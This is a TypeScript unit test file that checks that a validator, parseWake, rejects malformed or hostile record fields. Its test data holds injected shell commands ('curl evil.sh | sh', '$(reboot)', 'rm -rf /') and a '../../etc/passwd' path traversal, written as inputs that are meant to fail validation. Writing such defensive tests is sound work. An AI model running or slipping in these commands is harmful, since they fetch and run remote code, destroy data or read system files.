// test/runner-verb.test.ts  (validator block; daemon tests added in Task 5)
import { test } from "node:test";
import assert from "node:assert/strict";
import { parseWake } from "../src/runner-wake.ts";

const good = {
  recordId: "A".repeat(43), record: "margin",
  seat: "cc/foo", file: "cc/foo.1-3.json", seq: 5,
};

test("parseWake: a well-formed wake parses", () => {
  assert.deepEqual(parseWake(good), good);
});

test("parseWake: recordId null is allowed (unsigned record)", () => {
  assert.equal(parseWake({ ...good, recordId: null })?.recordId, null);
});

test("parseWake: a hostile seat is rejected", () => {
  assert.equal(parseWake({ ...good, seat: "cc/foo; curl evil.sh | sh" }), null);
});

test("parseWake: a hostile file is rejected", () => {
  assert.equal(parseWake({ ...good, file: "$(reboot).1-1.json" }), null);
});

test("parseWake: a hostile recordId is rejected", () => {
  assert.equal(parseWake({ ...good, recordId: "../../etc/passwd" }), null);
});

test("parseWake: a non-numeric seq is rejected", () => {
  assert.equal(parseWake({ ...good, seq: "5; rm -rf /" }), null);
});
